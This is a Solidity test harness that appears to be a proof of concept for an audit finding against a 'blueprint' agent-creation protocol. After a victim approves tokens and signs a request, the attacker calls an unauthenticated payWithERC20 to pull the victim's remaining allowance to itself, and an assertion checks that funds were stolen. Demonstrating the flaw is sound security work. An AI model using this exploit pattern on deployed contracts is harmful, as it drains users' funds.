// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L08_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker = address(0xBEEF);
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim signs deployment request
        bytes32 pid = keccak256("project-l08");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Relayer submits signed request; protocol charges normal fee
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, PROPOSAL, address(0), SERVER, address(mockToken), sig);

        // Attacker redirects remaining allowance to self via unauthenticated payWithERC20
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertGt(afterBal - beforeBal, 0, "attacker did not steal funds");
    }
}
